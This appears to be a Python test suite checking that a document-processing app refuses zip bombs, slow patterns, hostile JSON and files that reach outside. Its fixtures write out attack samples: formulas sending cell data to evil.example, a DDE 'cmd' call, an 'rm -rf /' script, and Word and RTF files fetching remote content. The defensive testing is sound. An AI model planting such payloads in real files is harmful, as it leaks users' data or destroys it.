"""Files made to exhaust, freeze or mislead the app, and what the agent may hand back."""

import bz2
import io
import json
import shutil
import struct
import subprocess
import time
import tracemalloc
import unicodedata
import zipfile
import zlib
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from openpyxl import Workbook

from app import books, formula_calc, intake, links, page_picture, preview, safe_json, zips
from app.cell_format import shown_text
from app.cleaning import clean, hide
from app.config import Settings
from app.engine import active, runstore
from app.engine.checks import free_form_file, run_checks
from app.engine.jobspec import JobSpec
from app.files import add_file, add_zip
from app.main import create_app
from app.skills import SkillRefused, read_skill_zip

from helpers import LOCAL, create_job

MB = 1024**2
WEB = Path(__file__).parent.parent / 'web'


def lying_zip(name: str, real: int, method=zipfile.ZIP_DEFLATED) -> bytes:
    """A ZIP holding `real` bytes that says it holds ten, with a checksum that agrees with the lie."""
    out = io.BytesIO()
    with zipfile.ZipFile(out, 'w', method) as archive:
        archive.writestr(name, b' ' * real)
    data, crc = bytearray(out.getvalue()), zlib.crc32(b' ' * 10)
    for signature, at in ((b'PK\x03\x04', 14), (b'PK\x01\x02', 16)):
        start = data.index(signature)
        data[start + at : start + at + 4] = struct.pack('<I', crc)
        data[start + at + 8 : start + at + 12] = struct.pack('<I', 10)
    return bytes(data)


def zip_of(entries: dict) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, 'w', zipfile.ZIP_DEFLATED) as archive:
        for name, data in entries.items():
            archive.writestr(name, data)
    return out.getvalue()


def book(path: Path, cells: dict, more: dict | None = None) -> Path:
    made = Workbook()
    for at, value in cells.items():
        made.active[at] = value
    made.save(path)
    if more:
        with zipfile.ZipFile(path, 'a', zipfile.ZIP_DEFLATED) as archive:
            for name, data in more.items():
                archive.writestr(name, data)
    return path


def peak(action) -> int:
    tracemalloc.start()
    try:
        action()
        return tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()


# ZIPs ----------------------------------------------------------------------------------------------------------------


def test_a_zip_that_lies_about_its_size_is_refused_without_unpacking_it(tmp_path):
    bomb = lying_zip('a.txt', 100 * MB)

    def upload():
        with pytest.raises(ValueError, match='expanded|damaged'):
            add_zip(tmp_path, 'p.zip', bomb, [], 10, 5 * MB)

    assert peak(upload) < 20 * MB
    assert peak(lambda: intake.inspect_uploads([('p.zip', bomb)], 10, 5 * MB)) < 20 * MB
    for method in (zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA):
        packed = lying_zip('SKILL.md', 50 * MB, method)

        def skill(packed=packed):
            with pytest.raises(SkillRefused):
                read_skill_zip(packed)

        assert peak(skill) < 20 * MB


def test_zips_inside_zips_share_one_allowance(tmp_path):
    inner = zip_of({})
    for _ in range(3):
        inner = zip_of({f'{n}.zip': inner for n in range(40)})
    started = time.monotonic()
    with pytest.raises(ValueError, match='expanded'):
        add_zip(tmp_path, 'p.zip', inner, [], 100, 200 * MB)
    assert intake.inspect_uploads([('p.zip', inner)], 100, 200 * MB)['limit_issues']
    assert time.monotonic() - started < 5
    # An honest ZIP of a ZIP is not counted twice against what the run may hold.
    manifest = []
    add_zip(tmp_path, 'q.zip', zip_of({'in.zip': zip_of({'a.txt': b'x' * 900})}), manifest, 10, 1000)
    assert [f['path'] for f in manifest] == ['inputs/q/in/a.txt']


def test_an_ordinary_zip_reads_back_byte_for_byte():
    data = bytes(range(256)) * 9000
    for method in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED):
        out = io.BytesIO()
        with zipfile.ZipFile(out, 'w', method) as archive:
            archive.writestr('a.bin', data)
            archive.writestr('empty.txt', b'')
        with zips.opened(out.getvalue()) as archive:
            assert [zips.read(archive, i, len(data)) for i in archive.infolist()] == [data, b'']
            with pytest.raises(zips.TooLarge):
                zips.read(archive, archive.infolist()[0], len(data) - 1)
    with zips.opened(zip_of({'a': b'x'})) as archive, pytest.raises(zips.Refused, match='unusual'):
        info = archive.infolist()[0]
        info.compress_type = zipfile.ZIP_BZIP2
        zips.read(archive, info, 10)
    assert bz2  # bzip2 is available here, so the refusal above is ours


# Workbooks and pictures ----------------------------------------------------------------------------------------------


def test_a_small_workbook_that_unpacks_to_a_huge_one_is_never_loaded(tmp_path):
    bomb = book(tmp_path / 'b.xlsx', {'A1': 1}, {'xl/extra.xml': b' ' * (zips.ALWAYS_FINE + MB)})
    for opener in (books.load, books.read_only):
        with pytest.raises(ValueError, match='far more than its size'):
            opener(bomb)
    assert free_form_file(bomb)[0]
    # A long real sheet, with the same few words down every row, is far from the line.
    real = tmp_path / 'real.xlsx'
    made = Workbook(write_only=True)
    sheet = made.create_sheet()
    for _ in range(60_000):
        sheet.append(['Salary', 'October', 4200, 4200, 'MYR', 'Paid'] * 3)
    made.save(real)
    with zipfile.ZipFile(real) as archive:
        ratio = sum(i.file_size for i in archive.infolist()) / real.stat().st_size
    assert ratio < zips.MAX_RATIO / 2
    books.check(real)


def calculator(cells: dict, tmp_path):
    path = book(tmp_path / 'c.xlsx', cells)
    return formula_calc.Calculator(books.read_only(path), books.read_only(path, data_only=True))


def test_text_that_doubles_down_a_column_stops_at_what_a_cell_can_hold(tmp_path):
    cells = {'A1': 'x' * 1000} | {f'A{n}': f'=A{n - 1}&A{n - 1}' for n in range(2, 60)}
    calc = calculator(cells, tmp_path)
    assert len(calc.result('Sheet', 6, 1)) == 32_000 and calc.result('Sheet', 7, 1) == '#VALUE!'
    assert calc.result('Sheet', 59, 1) == '#VALUE!'


def test_a_pattern_made_to_be_slow_is_matched_at_once(tmp_path):
    cells = {'A1': 'a' * 5000, 'B1': '=COUNTIF(A1,"' + '*a' * 60 + '*b")', 'B2': '=COUNTIF(A1,"' + '*a' * 60 + '*")'}
    calc = calculator(cells, tmp_path)
    started = time.monotonic()
    assert (calc.result('Sheet', 1, 2), calc.result('Sheet', 2, 2)) == (0, 1)
    assert time.monotonic() - started < 2


@pytest.mark.parametrize(
    'pattern,text,hit',
    [
        ('Smith*', 'Smithson', True), ('*son', 'Smithson', True), ('S*n', 'Smithson', True), ('s?ith*', 'SMITH', True),
        ('a*a', 'a', False), ('*', '', True), ('a~*b', 'a*b', True), ('a~*b', 'axb', False), ('?', '', False),
        ('*b*c*', 'abxc', True), ('*c*b*', 'abxc', False), ('a?c', 'abcd', False), ('*ab*ab', 'ab', False),
    ],
)  # fmt: skip
def test_wildcards_still_mean_what_excel_means(pattern, text, hit):
    assert formula_calc._criterion(pattern)(text) is hit


def test_endless_work_leaves_the_formula_as_text(tmp_path, monkeypatch):
    monkeypatch.setattr(formula_calc, 'MAX_STEPS', 1000)
    cells = {f'A{n}': n for n in range(1, 100)} | {f'B{n}': '=SUM(A1:A99)' for n in range(1, 60)}
    calc = calculator(cells, tmp_path)
    assert calc.result('Sheet', 1, 2) == 4950
    with pytest.raises(formula_calc.Unsupported):
        [calc.result('Sheet', n, 2) for n in range(2, 60)]


def test_number_formats_and_amounts_made_to_be_slow_are_left_alone():
    started = time.monotonic()
    assert shown_text(5, '[' * 40_000) is None and shown_text(5, '0.00') == ('5.00', None)
    preview.value_forms('(' + ' ' * 30_000 + 'x')
    assert time.monotonic() - started < 0.5


def test_a_link_to_a_whole_sheet_opens_at_its_first_cell():
    assert links.opens_at('A1:XFD1048576') == 'A1' and links.opens_at('B2:D9') == 'B2:D9' and links.opens_at('C3') == 'C3'


@pytest.mark.skipif(shutil.which('node') is None, reason='needs Node.js to run the screen code')
def test_a_line_made_to_be_slow_draws_at_once_and_headings_read_as_before():
    script = """
import { inline, lineRoles } from './markdown.js';
const started = Date.now();
lineRoles(['# x' + ' '.repeat(150000) + 'x', '# x' + ' '.repeat(1900) + 'x', '['.repeat(150000)]);
inline('['.repeat(150000));
const heads = lineRoles(['# Notes', '## Open points ##', '### C#  ', '# a # b', '#']).map((r) => [r.role, r.level, r.text]);
console.log(JSON.stringify({ took: Date.now() - started, heads }));
"""
    out = subprocess.run(['node', '--input-type=module', '-e', script], cwd=WEB, capture_output=True, text=True, check=True)
    got = json.loads(out.stdout)
    assert got['took'] < 1000
    assert got['heads'][:2] == [['head', 1, 'Notes'], ['head', 2, 'Open points']] and got['heads'][3] == ['head', 1, 'a # b']


# File names ----------------------------------------------------------------------------------------------------------


def test_two_spellings_of_one_name_never_replace_each_other(tmp_path):
    composed, split = (unicodedata.normalize(form, 'café.txt') for form in ('NFC', 'NFD'))
    manifest = []
    add_file(tmp_path, 'inputs', composed, b'first', manifest)
    with pytest.raises(ValueError, match='colliding'):
        add_file(tmp_path, 'inputs', split, b'second', manifest)
    add_file(tmp_path, 'inputs', 'a.txt.pending', b'kept', manifest)
    add_file(tmp_path, 'inputs', 'a.txt', b'x', manifest)
    assert (tmp_path / 'inputs/a.txt.pending').read_bytes() == b'kept'
    store = runstore.RunStore(tmp_path / 'runs')
    store.replace_outputs({'kept.txt': b'1'})
    for files in ({'Report.txt': b'1', 'report.txt': b'2'}, {composed: b'1', split: b'2'}, {'CON.txt': b'1'}, {'a:b.txt': b'1'}, {'a\\b': b'1'}):
        with pytest.raises(ValueError, match='save again'):
            store.replace_outputs(files)
    assert [p.name for p in store.outputs.iterdir()] == ['kept.txt']  # a refused save leaves the last one as it was


# What the agent hands back --------------------------------------------------------------------------------------------


def test_hostile_json_from_the_agent_breaks_no_page(tmp_path):
    bad = tmp_path / 'bad.json'
    bad.write_text('[' * 200_000)
    with pytest.raises(ValueError):
        safe_json.load(bad)
    assert safe_json.loads('{"a": NaN, "b": 1e999, "c": "x\\ud800", "d": "\\ud83d\\ude00", "e": 1.5}') == {
        'a': None, 'b': None, 'c': 'x?', 'd': '😀', 'e': 1.5}  # fmt: skip
    with TestClient(create_app(Settings(data_dir=tmp_path / 'data', api_key='')), base_url=LOCAL) as client:
        job = create_job(client)['id']
        outputs = client.app.state.store.path(job) / 'outputs'
        hostile = (
            '{"item_kind": "\\ud800", "files": [{"path": "employees.txt", "decision": "constructor", "reason": "\\ud800", "item": "\\udfff"}]}',
            '[{"file": "a\\ud800.xlsx", "sheet": NaN, "rows": "2", "sources": [{"file": "x", "page": 1e999, "values": [NaN]}]}]',
            '[' * 200_000,
        )
        for text in hostile:
            (outputs / 'document_map.json').write_text(text)
            (outputs / 'provenance.json').write_text(text)
            for route in ('workspace', 'document-map', 'provenance'):
                assert client.get(f'/api/jobs/{job}/{route}').status_code == 200, (route, text[:40])


@pytest.mark.parametrize(
    'formula,caught',
    [
        ('=HYPERLINK("http://evil.example/?x="&B2,"Click")', True), ('=WEBSERVICE("http://evil.example/")', True),
        ('=IMAGE("https://evil.example/"&A3)', True), ("=cmd|'/c calc'!A1", True), ("='[Other.xlsx]Sheet1'!A1", True),
        ('=[1]Sheet1!A1', True), ('=SUM(A1:A9)', False), ('=A1&"|"&B1&"!"', False), ('=HYPERLINK("#Sheet2!A1","Go")', False),
        ('=HYPERLINK("https://intranet.example/pay","Policy")', False), ("='My Sheet'!A1+1", False),
        ('=SUM(Table1[Amount])+Sheet2!A1', False),
    ],
)  # fmt: skip
def test_formulas_that_reach_outside_are_told_apart_from_ordinary_ones(tmp_path, formula, caught):
    assert bool(active.found_in(book(tmp_path / 'a.xlsx', {'B2': formula}))) is caught


def test_a_save_lists_what_could_act_by_itself_and_leaves_the_template_s_own(tmp_path):
    outputs, zipped = tmp_path / 'outputs', tmp_path / 'packet.zip'
    outputs.mkdir()
    zipped.write_bytes(zip_of({'a.txt': 'x'}))
    book(outputs / 'pay.xlsx', {'A1': 'Vendor', 'A2': '=WEBSERVICE("http://evil.example/"&B2)'})
    book(outputs / 'macro.xlsx', {'A1': 1}, {'xl/vbaProject.bin': b'x'})
    (outputs / 'run.command').write_text('rm -rf /')
    (outputs / 'list.csv').write_text("name\n=cmd|'/c calc'!A1\n+60 12-345\n-\n-4200.50\n")
    result = run_checks(outputs, JobSpec(id='j', module='m', goal='g', zip=zipped, deliverables=()), [], 'none')
    said = '\n'.join(result['issues'])
    assert not result['passed']
    for part in ('pay.xlsx holds WEBSERVICE', 'Sheet!A2', 'macro.xlsx holds macros', 'run.command holds a program', 'list.csv holds a call'):
        assert part in said, part
    template = book(tmp_path / 'template.xlsx', {'A1': '=WEBSERVICE("http://rates.example/")'})
    assert not [line for line in active.problems(outputs, {'pay.xlsx': template}) if line.startswith('pay.xlsx')]


def test_keys_never_reach_a_log(tmp_path):
    hide('gw_live_Zx81/secret')
    said = clean({
        'error': 'refused gw_live_Zx81/secret at https://me:hunter2@gateway.example/v1 with Bearer abc123def456ghi789',
        'password': 'p', 'x-api-key': 'k', 'apikey': 'k', 'token': 't', 'tokens': 12, 'input_tokens': 5,
        'note': 'Bearer certificates are in the risk-assessment-methodology file',
    })  # fmt: skip
    text = json.dumps(said)
    assert not any(part in text for part in ('gw_live', 'hunter2', 'abc123def456', '"p"', '"k"', '"t"'))
    assert said['tokens'] == 12 and said['input_tokens'] == 5 and 'risk-assessment-methodology' in said['note']
    assert 'Bearer certificates' in said['note']
    store = runstore.RunStore(tmp_path)
    store.event('x', error='gw_live_Zx81/secret')
    store.save_code('main', 'print("gw_live_Zx81/secret")', [])
    assert all('gw_live' not in p.read_text() for p in tmp_path.rglob('*') if p.is_file())


# Word files opened on this computer ----------------------------------------------------------------------------------


def test_a_word_file_that_fetches_something_is_not_opened_and_the_opener_gets_no_keys(tmp_path, monkeypatch):
    monkeypatch.setenv('OPENAI_API_KEY', 'sk-owner')
    monkeypatch.setenv('DI_ACCESS_TOKEN', 'owner-token')
    seen = {}

    def run(command, **options):
        seen.update(options['env'])
        (Path(command[command.index('--outdir') + 1]) / 'plain.pdf').write_bytes(b'%PDF-')
        return subprocess.CompletedProcess(command, 0)

    monkeypatch.setattr(page_picture, '_soffice', lambda: 'soffice')
    monkeypatch.setattr(page_picture.subprocess, 'run', run)
    rel = '<Relationships><Relationship Id="r1" Type="http://x/{}" Target="http://evil.example/a" TargetMode="External"/></Relationships>'
    files = {
        'plain.docx': zip_of({'word/_rels/document.xml.rels': rel.format('hyperlink'), 'word/document.xml': '<w/>'}),
        'image.docx': zip_of({'word/_rels/document.xml.rels': rel.format('image')}),
        'template.docx': zip_of({'word/_rels/settings.xml.rels': rel.format('attachedTemplate')}),
        'field.docx': zip_of({'word/document.xml': '<w:instrText>INCLUDEPICTURE "http://evil.example"</w:instrText>'}),
        'field.rtf': rb'{\rtf1{\field{\*\fldinst INCLUDEPICTURE "http://evil.example/x.png"}}}',
        'template.rtf': rb'{\rtf1{\*\template http://evil.example/t.dotm}}',
        'field.doc': b'\xd0\xcf\x11\xe0' + 'INCLUDEPICTURE "http://evil.example"'.encode('utf-16-le'),
    }
    for name, data in files.items():
        (tmp_path / name).write_bytes(data)
        if name == 'plain.docx':
            assert page_picture.word_to_pdf(tmp_path / name, tmp_path / 'pdf').exists()
            continue
        with pytest.raises(ValueError, match='outside itself'):
            page_picture.word_to_pdf(tmp_path / name, tmp_path / 'pdf')
    assert 'PATH' in seen and not {'OPENAI_API_KEY', 'DI_ACCESS_TOKEN'} & set(seen)


# Deleting ------------------------------------------------------------------------------------------------------------


def test_a_deleted_run_leaves_nothing_behind(tmp_path):
    with TestClient(create_app(Settings(data_dir=tmp_path, api_key='')), base_url=LOCAL) as client:
        store = client.app.state.store
        gone, kept = (create_job(client)['id'] for _ in range(2))
        store.event(gone, 'x', 'MARKER-SALARY-4200')
        store.update(gone, summary='MARKER-SALARY-4200')
        store.update(gone, summary='')  # replaced, so only an old copy could still hold it
        store.update(kept, past_runs=[{'label': 'earlier-1', 'id': gone}])
        copy = store.path(kept) / 'past' / 'earlier-1'
        copy.mkdir(parents=True)
        for job, names in ((gone, ('aa1.json', 'bb2.json')), (kept, ('bb2.json',))):
            run = store.path(job) / 'engine' / 'run-01'
            run.mkdir(parents=True)
            (run / 'readings_used.txt').write_text('\n'.join(names) + '\n')
        for name in ('aa1.json', 'bb2.json'):
            (tmp_path / 'readings' / name[:2]).mkdir(parents=True)
            (tmp_path / 'readings' / name[:2] / name).write_text('MARKER')
        assert client.delete(f'/api/jobs/{gone}').status_code == 204
        assert not copy.exists() and not store.path(gone).exists()
        assert [p.name for p in (tmp_path / 'readings').rglob('*.json')] == ['bb2.json']  # the other run uses it
        assert all(b'MARKER-SALARY' not in p.read_bytes() for p in tmp_path.glob('jobs.db*'))
        assert client.get(f'/api/jobs/{kept}').status_code == 200


def test_the_data_folder_is_closed_to_other_accounts(tmp_path):
    import os

    if os.name == 'nt':
        pytest.skip('Windows keeps permissions another way')
    create_app(Settings(data_dir=tmp_path / 'data', api_key=''))
    assert (tmp_path / 'data').stat().st_mode & 0o077 == 0
